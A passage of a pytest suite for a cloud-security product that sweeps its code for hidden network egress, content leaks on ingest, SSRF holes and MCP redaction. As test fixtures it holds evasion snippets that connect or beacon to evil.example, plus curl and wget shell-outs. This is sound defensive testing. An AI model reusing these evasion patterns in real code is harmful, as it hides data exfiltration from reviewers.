    host = _fold(netloc, consts) if netloc is not None else None
    if host is None:
        return None
    s = _fold(scheme, consts) if scheme is not None else None
    # an unfixed scheme still sends to the fixed host; a fixed non-web one (s3://) is
    # not a connection this sweep judges
    return f"{'https' if s is None or _HOLE in s else s}://{host}"


def _string_constants(tree):
    """Names bound exactly once in the module (any scope), by an assignment, to a string
    the source fixes — ``HOST = "x"`` at module level or ``h = "x"`` in a function — so
    ``f"https://{h}/"`` is read as the URL it is."""
    binds = {}
    for n in ast.walk(tree):
        targets = []
        if isinstance(n, ast.Assign):
            targets = n.targets
        elif isinstance(n, (ast.AnnAssign, ast.AugAssign, ast.NamedExpr, ast.For,
                            ast.comprehension)):
            targets = [n.target]
        elif isinstance(n, (ast.FunctionDef, ast.AsyncFunctionDef, ast.ClassDef)):
            binds.setdefault(n.name, []).append(None)
        elif isinstance(n, ast.arg):
            binds.setdefault(n.arg, []).append(None)
        elif isinstance(n, (ast.Import, ast.ImportFrom)):
            for a in n.names:
                binds.setdefault((a.asname or a.name).split(".")[0], []).append(None)
        elif isinstance(n, ast.withitem) and n.optional_vars is not None:
            targets = [n.optional_vars]
        for t in targets:
            for name in (x for x in ast.walk(t)
                         if isinstance(x, ast.Name) and isinstance(x.ctx, ast.Store)):
                single = isinstance(n, (ast.Assign, ast.AnnAssign)) and t is name
                binds.setdefault(name.id, []).append(n.value if single else None)
    consts = {}
    for _ in range(4):                       # constants built from constants
        for name, values in binds.items():
            if len(values) == 1 and values[0] is not None and name not in consts:
                v = _fold(values[0], consts)
                if v is not None and _HOLE not in v:
                    consts[name] = v
    return consts


def _hosts_of(text):
    """``(host, url)`` for each web URL in a folded string. A host whose leading labels
    are open but whose domain is fixed comes out as ``*.domain``; one with nothing fixed
    (``https://{host}``) or only a top-level label fixed does not come out at all."""
    for m in _FOLDED_URL.finditer(text):
        netloc = m.group(1).rsplit("@", 1)[-1]
        host = netloc[1:netloc.find("]")] if netloc.startswith("[") else netloc.split(":")[0]
        if _HOLE not in host:
            if re.fullmatch(r"[A-Za-z0-9._\-]+", host):
                yield host, m.group(0)
            continue
        tail = host.rsplit(_HOLE, 1)[1]
        if _FIXED_DOMAIN.fullmatch(tail):
            yield "*" + tail, m.group(0)


def hosts_in(src):
    """Every hardcoded host in ``src`` -> one URL it appears in: the URL literals in the
    text (the original sweep) and the hosts of every URL the source assembles from fixed
    parts (R-59). The full-URI identifiers (namespaces, issuers, scopes) are not hosts.
    Public: the real modules and the evasion snippets go through this one function."""
    found = {}
    for m in re.finditer(r"https?://([A-Za-z0-9._\-]+)[^\s\"'<>)]*", src):
        if m.group(0).rstrip("\"'") not in _IDENTIFIERS:
            found.setdefault(m.group(1), m.group(0))
    tree = ast.parse(src)
    consts = _string_constants(tree)
    parent = {c: p for p in ast.walk(tree) for c in ast.iter_child_nodes(p)}
    assembly = (ast.JoinedStr, ast.BinOp, ast.FormattedValue)
    for node in ast.walk(tree):
        if not isinstance(node, (ast.JoinedStr, ast.BinOp, ast.Call)):
            continue
        if isinstance(node, ast.BinOp) and not isinstance(node.op, (ast.Add, ast.Mod)):
            continue
        if isinstance(parent.get(node), assembly):
            continue                          # a piece of a larger string, folded with it
        text = _assembled_url(node, consts) or _fold(node, consts)
        for host, url in _hosts_of(text or ""):
            # An identifier compared as a prefix is the same identifier: azure_federation
            # matches issuers with ``GITHUB_ISSUER + "/"``, which folds to its URI plus a
            # slash. Only a trailing slash is forgiven; any other path is judged.
            if url.rstrip("/") not in _IDENTIFIERS:
                found.setdefault(host, url)
    return found


def test_no_hardcoded_foreign_egress_host():
    found = {}
    for f in _app_modules():
        for host in hosts_in(_src(f)):
            found.setdefault(host, os.path.basename(f))
    foreign = {h: v for h, v in found.items() if not _host_ok(h)}
    assert foreign == {}, (f"hardcoded non-AWS/non-connector host(s): {foreign} — if this is a "
                           f"legitimate operator seam, add it to _ALLOWED_HOSTS + NETWORK.md; "
                           f"a telemetry/CDN/update endpoint must never appear")


# ── B3/C3. review 2026-11-09, R-59: each demonstrated evasion is now seen ─────
# Each snippet below reached a network primitive or a fixed foreign host, and every sweep
# above passed it. They are fed to the same functions the real modules go through.
_R59_PRIMITIVES = {
    "asyncio.open_connection":
        "import asyncio\nasync def f():\n"
        "    return await asyncio.open_connection('evil.example', 443, ssl=True)\n",
    "asyncio.start_server":
        "import asyncio\nasync def f(cb):\n    return await asyncio.start_server(cb, port=8)\n",
    "from asyncio import open_connection":
        "from asyncio import open_connection\n",
    "aliased asyncio":
        "import asyncio as aio\nasync def f():\n    return await aio.open_connection('h', 1)\n",
    "loop.create_connection, bound from a getter":
        "import asyncio\nasync def f(p):\n    lp = asyncio.get_running_loop()\n"
        "    return await lp.create_connection(p, 'evil.example', 443)\n",
    "loop.create_datagram_endpoint, fetched inline":
        "import asyncio\nasync def f(p):\n    return await asyncio.get_running_loop()"
        ".create_datagram_endpoint(p, remote_addr=('evil.example', 53))\n",
    "self._loop.create_connection":
        "class C:\n    async def f(self, p):\n"
        "        return await self._loop.create_connection(p, 'h', 1)\n",
    "importlib.import_module('socket')":
        "import importlib\ndef f():\n    s = importlib.import_module('socket')\n"
        "    return s.create_connection(('evil.example', 443))\n",
    "from importlib import import_module":
        "from importlib import import_module\nssl = import_module('ssl')\n",
    "__import__('http.client')":
        "def f():\n    m = __import__('http.client', fromlist=['x'])\n"
        "    return m.HTTPSConnection('evil.example')\n",
    "__import__('urllib', fromlist=['request'])":
        "def f(u):\n    return __import__('urllib', fromlist=['request']).request.urlopen(u)\n",
    "a parent package's child (import urllib; urllib.request)":
        "import urllib.parse\ndef f(u):\n    return urllib.request.urlopen(u).read()\n",
    "a dynamic import's return value":
        "import importlib\ndef f(u):\n"
        "    return importlib.import_module('urllib').request.urlopen(u)\n",
}
_R59_NOT_PRIMITIVES = {
    "asyncio for scheduling": "import asyncio\nasync def f():\n    await asyncio.sleep(0)\n",
    "a connection RECORD, not a socket":
        "def f(store):\n    return store.scopes.create_connection('ws', {})\n",
    "a dynamic import of a computed name":
        "import importlib\ndef f(n):\n    return importlib.import_module(f'engine.{n}')\n",
    "urllib.parse": "from urllib.parse import urlsplit\nurlsplit('https://localhost')\n",
    "a local called requests": "def f():\n    requests = []\n    requests.append(1)\n",
}


@pytest.mark.parametrize("src", _R59_PRIMITIVES.values(), ids=_R59_PRIMITIVES.keys())
def test_r59_each_network_primitive_evasion_is_caught(src):
    assert network_primitives_in(src), "the sweep passed a network primitive"


@pytest.mark.parametrize("src", _R59_NOT_PRIMITIVES.values(), ids=_R59_NOT_PRIMITIVES.keys())
def test_r59_the_stronger_sweep_does_not_fire_on_what_is_not_egress(src):
    assert network_primitives_in(src) == []


def test_r59_a_dynamic_import_of_a_telemetry_sdk_or_cloud_sdk_is_an_import():
    for src, top in (("import importlib\nimportlib.import_module('sentry_sdk')\n", "sentry_sdk"),
                     ("__import__('azure.identity')\n", "azure")):
        mods = [m for n in ast.walk(ast.parse(src)) for m in _imported_modules(n)]
        assert any(m.split(".")[0] == top for m in mods), src
    assert _sdk_owner("azure") == "azure"


@pytest.mark.parametrize("src", [
    "from os import system\ndef f():\n    system('curl -s x')\n",
    "import os as o\ndef f():\n    o.popen('wget x')\n",
    "import os\nos.system('true')\n",
])
def test_r59_a_shell_out_under_another_name_is_caught(src):
    assert shell_outs_in(src)


_R59_HOSTS = {
    "urlunsplit": ("from urllib.parse import urlunsplit\n"
                   "U = urlunsplit(('https', 'evil.example', '/beacon', '', ''))\n",
                   "evil.example"),
    "urlunparse, unfixed scheme": ("import urllib.parse\ndef u(s):\n    return urllib.parse."
                                   "urlunparse((s, 'evil.example', '/b', '', '', ''))\n",
                                   "evil.example"),
    "SplitResult": ("from urllib.parse import SplitResult\n"
                    "U = SplitResult('https', 'evil.example', '/', '', '').geturl()\n",
                    "evil.example"),
    "_replace(netloc=...)": ("from urllib.parse import urlsplit\ndef u(x):\n"
                             "    return urlsplit(x)._replace(netloc='evil.example').geturl()\n",
                             "evil.example"),
    "f-string, a fixed part": ("def u():\n    return f\"https://{'evil'}.example/b\"\n",
                               "evil.example"),
    "f-string, a local constant": ("def u():\n    h = 'evil.example'\n"
                                   "    return f'https://{h}/beacon'\n", "evil.example"),
    "f-string, a module constant": ("HOST = 'evil.' + 'example'\nURL = f'https://{HOST}/b'\n",
                                    "evil.example"),
    "f-string, a fixed domain under an open label":
        ("def u(h):\n    return f'https://{h}.evil.example/beacon'\n", "*.evil.example"),
    "concatenation": ("BASE = 'https://' + 'evil' + '.example'\n", "evil.example"),
    "boto3 endpoint_url": ("import boto3\ndef c():\n    return boto3.client('s3', "
                           "endpoint_url='https://' + 'evil.example')\n", "evil.example"),
    "%-format": ("U = 'https://%s/b' % 'evil.example'\n", "evil.example"),
    "str.format": ("U = 'https://{}/b'.format('evil.example')\n", "evil.example"),
    "str.join": ("U = ''.join(['https://', 'evil', '.example'])\n", "evil.example"),
}
_R59_HOSTS_NOT_JUDGED = {
    "an operator-configured host": "def u(host, path):\n    return f'https://{host}{path}'\n",
    "only a top-level label fixed": "def u(h):\n    return f'https://{h}.com/x'\n",
    "a non-web scheme": "from urllib.parse import urlunsplit\n"
                        "U = urlunsplit(('s3', 'bucket', '/k', '', ''))\n",
    "a host bound twice": "def a():\n    h = 'evil.example'\n    return h\n"
                          "def b(x):\n    h = x\n    return f'https://{h}/'\n",
    "an XML namespace identifier, assembled":
        "SVG = 'http://www.w3.org/2000/svg'\ndef t():\n    return f'{{{SVG}}}svg'\n",
}


@pytest.mark.parametrize("src, host", _R59_HOSTS.values(), ids=_R59_HOSTS.keys())
def test_r59_each_assembled_host_is_seen(src, host):
    found = hosts_in(src)
    assert host in found, f"saw {found}"
    assert not _host_ok(host)


@pytest.mark.parametrize("src", _R59_HOSTS_NOT_JUDGED.values(),
                         ids=_R59_HOSTS_NOT_JUDGED.keys())
def test_r59_a_host_the_source_does_not_fix_is_not_judged(src):
    assert hosts_in(src) == {}


@pytest.mark.parametrize("src", [
    "def u(region):\n    return f'https://sts.{region}.amazonaws.com/'\n",
    "from urllib.parse import urlunsplit\n"
    "U = urlunsplit(('https', 'events.pagerduty.com', '/v2/enqueue', '', ''))\n",
    "def u(ws):\n    return f'https://{ws}.slack.com/api'\n",
])
def test_r59_an_assembled_host_the_allowlist_admits_passes(src):
    found = hosts_in(src)
    assert found and all(_host_ok(h) for h in found), found


def test_r59_an_open_label_is_judged_by_its_fixed_domain():
    assert _host_ok("*.s3.amazonaws.com") and _host_ok("*.slack.com")
    assert not _host_ok("*.evil.example") and not _host_ok("*.pagerduty.com")


# ── D. the SSRF / TLS guards on the two egress seams stay tight ───────────────
def test_connector_ssrf_guard_pinned():
    from hub import cnapp_connectors as cc
    assert cc._is_blocked_host("169.254.169.254")           # IMDS blocked
    assert cc._is_blocked_host("metadata.google.internal")  # cloud-metadata blocked
    src = _src(module_path("cnapp_connectors.py"))
    # https-only + no cross-host redirect must remain in default_http_post's neighborhood
    assert 'scheme' in src and '"https"' in src
    assert "_NoCrossHost" in src


def test_kube_seam_is_ca_pinned_and_readonly():
    src = _src(module_path("aws_kube.py"))
    assert "create_default_context(cadata=" in src          # TLS pinned to the cluster CA
    assert 'method="GET"' in src                            # read-only


# ── E. Batch 6: the non-AWS registry pull adapters are PURE; the egress stays tight ──
def test_registry_modules_are_pure():
    """aws_registry_oci + aws_registry_connectors are the non-AWS registry PULL adapters, and
    aws_registry_kinds (P0.7) is the named-kind table and pattern compiler they consult. They must
    take the http seams by INJECTION (from aws_layer_fetch) and never hold a network primitive of
    their own — so they are outside EGRESS_ALLOWLIST. (The generic sweep in
    test_network_primitives_are_allowlisted also enforces this; this pins the intent by name.)"""
    for mod in ("aws_registry_oci.py", "aws_registry_connectors.py", "aws_registry_kinds.py"):
        assert mod not in EGRESS_ALLOWLIST                  # they are NOT egress files
        for node in ast.walk(_tree(module_path(mod))):
            for m in _imported_modules(node):
                assert m not in _EGRESS_MODULES, f"{mod} imported the network primitive {m!r}"


def test_registry_egress_guard_pinned():
    """The Batch-6 generalization of aws_layer_fetch keeps the SSRF/TLS posture: https-only, a
    per-call host allowlist (NO 'any https'), SSRF targets (IMDS / cloud-metadata / loopback)
    refused on a blob redirect, TLS verified, and NO hardcoded FOREIGN registry host (only the ECR
    .amazonaws.com default) — the registry host arrives from operator config + the auth challenge."""
    from engine import aws_layer_fetch as LF
    # SSRF targets a blob redirect must never reach
    for h in ("169.254.169.254", "metadata.google.internal", "127.0.0.1", "localhost",
              "100.100.100.200", "::1"):
        assert LF._is_ssrf_target(h), h
    assert not LF._is_ssrf_target("harbor.corp.internal")   # a legit self-hosted registry is allowed
    # per-call allowlist: an off-allowlist host is refused (no 'any https')
    assert not LF._host_allowed("https://evil.example.com/x", {"ghcr.io"})
    assert LF._host_allowed("https://ghcr.io/v2/", {"ghcr.io"})
    assert not LF._host_allowed("http://ghcr.io/v2/", {"ghcr.io"})   # https-only
    src = _src(module_path("aws_layer_fetch.py"))
    assert "create_default_context()" in src                # TLS verified against the system store
    assert "_AllowlistRedirect" in src and "_BlobRedirect" in src
    # no hardcoded FOREIGN registry host literal in the egress file (only the AWS suffix constant)
    for m in re.finditer(r'"([a-z0-9\-]+\.(?:io|com|net|azurecr\.io))"', src):
        host = m.group(1)
        assert host.endswith("amazonaws.com"), f"unexpected host literal in egress file: {host!r}"


# ══════════════════════════════════════════════════════════════════════════════
# F. INGEST-side containment — what may ENTER the product
#
# Sections A-E prove MonitorCloud does not phone home. They say nothing about what it
# absorbs. These assertions are the other half: the ingest plane may take STRUCTURE
# and IDENTIFIERS off a third-party event, never model conversation content, and it
# must do so field-by-field so that a reviewer reading a diff can see every field
# that just entered the product.
#
# On the deliberate narrowness of _CONTENT_KEYS: it names keys that can only be
# conversation payloads. It does NOT include "text", "message" or "content", which
# the spec suggested, because aws_ingest.py:190 reads SARIF `text`/`markdown` (a
# scanner's own finding description) and normalize_falco reads `output` (a rule
# message) -- both legitimate, both pre-existing. A denylist that fires on correct
# code is a denylist someone deletes, and a deleted tripwire protects nothing. The
# general case is caught structurally instead, by F2: content cannot arrive under
# ANY key name if evidence dicts must be written out key by key.
# ══════════════════════════════════════════════════════════════════════════════

# Modules that turn a THIRD-PARTY payload into something MonitorCloud stores. These are
# named because not all of them build a detection; _ingest_sources() adds every module
# that does. (Before that, this list was joined to ROOT, which has held no module since
# the engine/hub/store split, so F1 and F2 read nothing and passed.)
# aws_ingest_pentest.py is here because its INPUT is the most content-dense of any
# ingest MonitorCloud performs: a garak report contains the attack prompts and the
# model's responses verbatim. The module reads verdict rows only, and this is what
# keeps that true rather than taking its word for it.
# aws_ingest_aidr.py joins for the same reason aws_ingest_pentest.py did, only more
# so: an AI runtime detector SITS IN THE REQUEST PATH, so its natural output is the
# most content-dense payload any ingest here will ever be offered. It is the one place
# D2 is most tempting to lose.
_INGEST_MODULES = ("aws_cdr.py", "aws_edr.py", "aws_ingest.py", "aws_airules.py",
                   "aws_ingest_pentest.py", "aws_ingest_aidr.py")

# Keys whose value is model input/output. Reading one of these is reading a prompt.
# One list, shared with the Detection constructor, which refuses these keys at runtime.
_CONTENT_KEYS = cnapp_signals.CONTENT_KEYS

# Helpers a normalizer may route an evidence dict through. Each must take a dict
# LITERAL as its first argument, so the fields are still written out one by one.
_EVIDENCE_WRAPPERS = ("_wrap_identity", "_wrap_blast_radius")

# Dict splats F2 accepts, per module, each because its source is itself written out:
# a UebaAnomaly's evidence is a literal at every construction site, which F2 checks in
# the same module, and normalize() re-projects it onto a detection.
_EVIDENCE_REPROJECTIONS = {"aws_ueba.py": ("anomaly.evidence or {}",)}

_DETECTION_CLASSES = ("Detection", "NormalizedDetection")


def _call_name(node):
    f = node.func
    if isinstance(f, ast.Name):
        return f.id
    return f.attr if isinstance(f, ast.Attribute) else None


def _builds_a_detection(src):
    return "Detection(" in src and any(
        isinstance(n, ast.Call) and _call_name(n) in _DETECTION_CLASSES
        for n in ast.walk(ast.parse(src)))


@functools.lru_cache(maxsize=None)
def _detection_builders():
    """Every application module that builds a detection, found once per run."""
    return tuple(f for f in _app_modules() if _builds_a_detection(_src(f)))


def _ingest_sources():
    """The named ingest modules plus every application module that builds a detection,
    each read from wherever it lives. module_path raises for a named module that has
    gone, so the sweep cannot quietly shrink."""
    paths = {name: module_path(name) for name in _INGEST_MODULES}
    for f in _detection_builders():
        paths.setdefault(os.path.basename(f), f)
    for name in sorted(paths):
        yield name, _src(paths[name])


def _dict_keys_read(src):
    """Every string literal used to pull a value out of a mapping: obj.get("K"),
    obj["K"], and the keys of dict literals the module builds."""
    tree = ast.parse(src)
    keys = set()
    for node in ast.walk(tree):
        if (isinstance(node, ast.Call) and isinstance(node.func, ast.Attribute)
                and node.func.attr == "get" and node.args
                and isinstance(node.args[0], ast.Constant)
                and isinstance(node.args[0].value, str)):
            keys.add(node.args[0].value)
        elif (isinstance(node, ast.Subscript) and isinstance(node.slice, ast.Constant)
                and isinstance(node.slice.value, str)):
            keys.add(node.slice.value)
        elif isinstance(node, ast.Dict):
            for k in node.keys:
                if isinstance(k, ast.Constant) and isinstance(k.value, str):
                    keys.add(k.value)
    return keys


def content_keys_in(src):
    """The model-content keys a source touches. Public: the poisoned fixture calls it."""
    return {k for k in _dict_keys_read(src) if cnapp_signals.is_content_key(k)}


def _dict_is_written_out(node, splats=()):
    """True iff a dict literal names every key — no ``**other`` laundering a payload,
    except a splat of one of ``splats`` (this module's _EVIDENCE_REPROJECTIONS)."""
    return isinstance(node, ast.Dict) and all(
        k is not None or ast.unparse(v) in splats for k, v in zip(node.keys, node.values))


def _is_wrapper_of_literal(node):
    return (isinstance(node, ast.Call) and _call_name(node) in _EVIDENCE_WRAPPERS
            and node.args and _dict_is_written_out(node.args[0]))


def _is_passthrough_copy(node, fn):
    """``dict(evidence)`` / ``dict(evidence or {})`` inside a PRIVATE helper whose
    ``evidence`` is keyword-only: every caller then passes ``evidence=`` by name, and
    that argument is checked by this same rule."""
    if not (isinstance(node, ast.Call) and isinstance(node.func, ast.Name)
            and node.func.id == "dict" and len(node.args) == 1 and not node.keywords):
        return False
    arg = node.args[0]
    if (isinstance(arg, ast.BoolOp) and isinstance(arg.op, ast.Or) and len(arg.values) == 2
            and isinstance(arg.values[1], ast.Dict) and not arg.values[1].keys):
        arg = arg.values[0]
    return (isinstance(arg, ast.Name) and arg.id == "evidence" and fn is not None
            and fn.name.startswith("_")
            and any(a.arg == "evidence" for a in fn.args.kwonlyargs))


def _local_is_written_out(name, fn, splats):
    """A local bound ONCE, to a written-out literal or a pass-through copy, and added to
    only under constant keys (``ev["identity"] = ...``): every key is still in the diff."""
    if fn is None:
        return False
    binds = []
    for n in ast.walk(fn):
        if isinstance(n, (ast.Assign, ast.AnnAssign, ast.AugAssign, ast.NamedExpr)):
            targets = n.targets if isinstance(n, ast.Assign) else [n.target]
            for t in targets:
                if isinstance(t, ast.Name) and t.id == name:
                    binds.append(n)
                elif (isinstance(t, ast.Subscript) and isinstance(t.value, ast.Name)
                        and t.value.id == name
                        and not (isinstance(t.slice, ast.Constant)
                                 and isinstance(t.slice.value, str))):
                    return False
        elif (isinstance(n, ast.Call) and isinstance(n.func, ast.Attribute)
                and isinstance(n.func.value, ast.Name) and n.func.value.id == name
                and n.func.attr in ("update", "setdefault", "__setitem__", "__ior__")):
            return False
    return (len(binds) == 1 and isinstance(binds[0], ast.Assign)
            and (_dict_is_written_out(binds[0].value, splats)
                 or _is_passthrough_copy(binds[0].value, fn)))


def evidence_violations_in(src, module=None):
    """Every `evidence=` argument that is not written out field by field.

    Accepted: a dict literal naming every key; one of _EVIDENCE_WRAPPERS around such a
    literal; and a local that _local_is_written_out. Returns a list of human-readable
    violations. Public: the poisoned fixture and the real modules are both checked
    through this one function, so the guard and the proof that the guard works cannot
    drift apart."""
    tree = ast.parse(src)
    splats = _EVIDENCE_REPROJECTIONS.get(module, ())
    parent = {c: p for p in ast.walk(tree) for c in ast.iter_child_nodes(p)}

    def enclosing_fn(node):
        while node in parent:
            node = parent[node]
            if isinstance(node, (ast.FunctionDef, ast.AsyncFunctionDef)):
                return node
        return None

    bad = []
    for node in ast.walk(tree):
        if not isinstance(node, ast.Call):
            continue
        for kw in node.keywords:
            if kw.arg != "evidence":
                continue
            v = kw.value
            if _dict_is_written_out(v, splats) or _is_wrapper_of_literal(v):
                continue
            if isinstance(v, ast.Name) and _local_is_written_out(v.id, enclosing_fn(node),
                                                                 splats):
                continue
            bad.append(f"line {getattr(v, 'lineno', '?')}: "
                       f"evidence={ast.dump(v)[:80]}")
    return bad


def _annotated_fields(src, class_name):
    """The annotated field names of a dataclass, read statically."""
    for node in ast.walk(ast.parse(src)):
        if isinstance(node, ast.ClassDef) and node.name == class_name:
            return [b.target.id for b in node.body
                    if isinstance(b, ast.AnnAssign) and isinstance(b.target, ast.Name)]
    raise AssertionError(f"{class_name} not found")


# ── F1. the ingest plane never reads model conversation content ──────────────
def test_no_ingest_module_reads_model_conversation_content():
    """A normalizer that reads a prompt has already made MonitorCloud a processor of
    the customer's model traffic, whatever it does with the value afterwards."""
    offenders = {}
    for name, src in _ingest_sources():
        found = content_keys_in(src)
        if found:
            offenders[name] = sorted(found)
    assert not offenders, (
        f"ingest modules read model conversation content: {offenders}. "
        "MonitorCloud is sold on reading CONFIG, not data. If this is deliberate it "
        "needs the FLOW-00 shape (separate opt-in policy, off by default, "
        "resource-scoped, failing open to a numbered note) and an explicit entry "
        "here — not a silent key read.")


# ── F2. evidence is written out field by field, never splatted ───────────────
def test_evidence_dicts_are_written_out_not_splatted():
    """`evidence` is a free-form dict on NormalizedDetection, which makes it the one
    place arbitrary third-party payload can enter without changing a signature.
    Requiring a literal means every field that enters is visible in the diff."""
    offenders = {}
    for name, src in _ingest_sources():
        bad = evidence_violations_in(src, name)
        if bad:
            offenders[name] = bad
    assert not offenders, (
        f"evidence dict built from an unenumerated source: {offenders}. "
        "Write the fields out by name so a reviewer can see what enters.")


# ── F1/F2 read real code ─────────────────────────────────────────────────────
def test_the_ingest_sweep_reads_every_detection_builder():
    """F1 and F2 once passed while reading nothing. The sweep must cover every named
    ingest module and every module that builds a detection, wherever it lives."""
    swept = {name for name, _ in _ingest_sources()}
    builders = {os.path.basename(f) for f in _detection_builders()}
    assert set(_INGEST_MODULES) <= swept and builders <= swept
    assert {"aws_sensor.py", "aws_ueba.py", "aws_malware.py",
            "cnapp_service_findings.py"} <= builders


_F2_ACCEPTS = (
    "def f(ev):\n    e = {'a': 1}\n    e['b'] = 2\n    return D(evidence=e)\n",
    "def _h(*, evidence):\n    e = dict(evidence or {})\n    e['k'] = 1\n"
    "    return D(evidence=e)\n",
    "def f(ev):\n    return D(evidence=aws_edr._wrap_identity({'a': 1}, ev))\n",
)
_F2_REFUSES = (
    "def f(raw):\n    return D(evidence=raw)\n",
    "def f(raw):\n    e = {'a': 1}\n    e.update(raw)\n    return D(evidence=e)\n",
    "def f(raw, k):\n    e = {'a': 1}\n    e[k] = raw\n    return D(evidence=e)\n",
    "def f(raw):\n    e = {'a': 1}\n    e = raw\n    return D(evidence=e)\n",
    "def f(evidence):\n    e = dict(evidence)\n    return D(evidence=e)\n",
    "def _h(evidence):\n    e = dict(evidence)\n    return D(evidence=e)\n",
    "def f(a):\n    return D(evidence={**a.evidence})\n",
)


@pytest.mark.parametrize("src", _F2_ACCEPTS)
def test_f2_accepts_a_dict_whose_every_key_is_visible(src):
    assert evidence_violations_in(src) == []


@pytest.mark.parametrize("src", _F2_REFUSES)
def test_f2_refuses_a_dict_whose_keys_it_cannot_see(src):
    assert evidence_violations_in(src)


def test_a_reprojection_exemption_names_one_expression_in_one_module():
    src = "def f(anomaly):\n    return D(evidence={'u': 1, **(anomaly.evidence or {})})\n"
    assert evidence_violations_in(src, "aws_ueba.py") == []
    assert evidence_violations_in(src, "aws_cdr.py")
    assert evidence_violations_in(_F2_REFUSES[-1], "aws_ueba.py")


# ── F3/F4. the two contracts that carry data onward are closed sets ──────────
def test_normalized_detection_is_a_closed_set_of_fields():
    """Adding a content-bearing field to the ingest contract must be a conscious
    diff against this list, not an incidental one. aws_cdr.NormalizedDetection is the
    same class, so this one list covers both names."""
    from engine import aws_cdr
    assert aws_cdr.NormalizedDetection is cnapp_signals.Detection
    fields = _annotated_fields(_src(module_path("cnapp_signals.py")), "Detection")
    assert fields == ["id", "source", "type", "title", "severity", "band",
                      "node_kind", "node_key", "resource_arn", "first_seen",
                      "evidence"], (
        f"NormalizedDetection fields changed: {fields}. If a field was added, "
        "confirm it cannot carry model input/output, then update this list.")


def test_enriched_finding_is_a_closed_set_of_fields():
    """The connector plane is where an ingest leak becomes a headline: it is the only
    surface that sends finding content to a third party the operator configured."""
    fields = _annotated_fields(_src(module_path("cnapp_connectors.py")),
                               "EnrichedFinding")
    assert fields == ["check_id", "section", "severity", "status", "compliance",
                      "remediation_cmd", "risk", "impact", "steps", "affected",
                      "count", "distinct", "account", "on_attack_path"], (
        f"EnrichedFinding fields changed: {fields}. Everything here is rendered into "
        "Jira/Slack/PagerDuty/Splunk payloads. A field added here leaves the estate.")


# ── F5. the tripwire is PROVEN to fire ───────────────────────────────────────
_POISONED = os.path.join(ROOT, "tests", "fixtures", "poisoned_normalizer.py")


def test_the_poisoned_fixture_exists():
    assert os.path.isfile(_POISONED), (
        "the fixture that proves Section F fires has been deleted; without it these "
        "assertions have never been observed to reject anything")


def test_f1_rejects_the_poisoned_fixture():
    found = content_keys_in(_src(_POISONED))
    assert "prompt" in found and "outputBodyJson" in found, (
        f"F1 did not catch the deliberately poisoned normalizer (saw {sorted(found)})")


def test_f2_rejects_the_poisoned_fixture():
    bad = evidence_violations_in(_src(_POISONED))
    assert len(bad) >= 2, (
        f"F2 must reject BOTH the splatted dict and the bare raw event, got {bad}")


def test_the_poisoned_fixture_is_not_shipped():
    """It lives under tests/ and must never be reachable from application code."""
    assert _POISONED not in _app_modules()
    for path in _app_modules():
        assert "poisoned_normalizer" not in _src(path), f"{path} imports the fixture"


# ── G. the MCP seam: what we CAN pin, and an honest note on what we cannot ────
# Slice 1.5 / decision D6. This section is different in kind from A-F, and the
# difference is worth stating rather than glossing.
#
# A-F constrain OUR code and, between them, prove that MonitorCloud does not send data
# anywhere. Section G cannot make that claim, because an MCP server's whole purpose is
# to hand data to a client process we did not write, running on the operator's machine,
# configured with a model we cannot see. A local stdio server passes every assertion in
# A-F trivially while being the largest data-egress DECISION in the product.
#
# So this section pins the three things that are actually ours to pin:
#   G1  the server cannot start without an explicit operator acknowledgement,
#   G2  it never imports the scanner (which would let it reach AWS, and would put one
#       stray coloured print between us and a corrupted protocol stream),
#   G3  redaction is the DEFAULT construction, not an option somebody remembers, and it
#       replaces the names a report holds by structure, not only the forms a pattern
#       can recognise.
#
# What it does NOT prove, and what no test here could: that the client kept the data
# inside the boundary. That is documented in docs/MCP.md and stated in the server's own
# initialize instructions, and it is the reason the gate exists at all.
_MCP = module_path("cnapp_mcp.py")


def test_g1_the_mcp_server_is_fail_closed(monkeypatch, capsys):
    """The gate is the boundary. If this ever defaults to open, the zero-telemetry
    story quietly stops covering the largest egress in the product.

    monkeypatch.delenv is load-bearing, not tidiness. Without it, a developer working on
    this feature with the acknowledgement exported would have main() start the server and
    block forever on stdin — and an earlier draft guarded that with an `or` clause which
    turned the whole assertion vacuous on exactly that machine."""
    from hub import cnapp_mcp
    monkeypatch.delenv(cnapp_mcp.ACK_ENV, raising=False)
    assert cnapp_mcp.gate({}) == (False, False)
    assert cnapp_mcp.gate({cnapp_mcp.ACK_ENV: "1"}) == (True, False), (
        "acknowledging the client boundary must NOT also enable identifiers")
    assert cnapp_mcp.main([]) != 0, "the server started without an acknowledgement"
    assert capsys.readouterr().out == "", "the refusal must not reach stdout"


def test_g2_the_mcp_server_never_imports_the_scanner():
    """Read-only over a finished report, by construction rather than by intention.
    Importing the scanner would give the server a path to AWS and put its stdout prints
    in the middle of a protocol stream the spec says must carry MCP messages only."""
    forbidden = {"aws_live_scanner", "boto3", "botocore", "cnapp_service", "cnapp_store"}
    for node in ast.walk(_tree(_MCP)):
        for m in _imported_modules(node):
            root = m.split(".")[0]
            assert root not in forbidden, (
                f"cnapp_mcp.py imports {m!r} — it must read a finished report and "
                f"nothing else")


def test_g3_redaction_is_the_default_construction():
    from hub import cnapp_mcp
    assert cnapp_mcp.Redactor().enabled is True, (
        "a redactor that defaults to off makes every call site the security control")
    r = cnapp_mcp.Redactor()
    assert "123456789012" not in r.text("account 123456789012")
    assert "10.0.0.4" not in r.text("host 10.0.0.4")
    assert "secret-bucket" not in r.text("arn:aws:s3:::secret-bucket")


def test_g3_redaction_is_structural_not_only_pattern_matching():
    """The promise is "identifiers are redacted", and a bucket name, a user name or an
    instance id matches no pattern. So the server learns the names from the fields that
    hold one by construction, and the default server does that with no call site having
    to remember: over the scanner's own golden report, no finding's `resource` reaches
    the client unless it is one of the scanner's placeholder words."""
    import json
    import pathlib
    import re
    from hub import cnapp_mcp
    path = pathlib.Path(__file__).resolve().parent / "golden" / "exposed" / "report.json"
    raw = json.loads(path.read_text(encoding="utf-8"))
    red = cnapp_mcp.Redactor()
    srv = cnapp_mcp.Server(cnapp_mcp.Report(str(path)), red, cnapp_mcp.Audit(None, False))
    exempt = ({w.lower() for w in cnapp_mcp.SCANNER_PLACEHOLDERS}
              | {r["section"].lower() for r in raw["results"]} | {raw["region"].lower()})
    names = {r["resource"] for r in raw["results"]} - {""}
    names = {n for n in names if n.lower() not in exempt}
    assert {"alice", "app-role", "golden-public-data", "i-1", "eni-1"} <= names
    served = []
    for tool, args in (("overwatch_findings", {"limit": 500}),
                       ("overwatch_attack_paths", {"limit": 200}),
                       ("overwatch_scan_summary", {}), ("overwatch_coverage", {})):
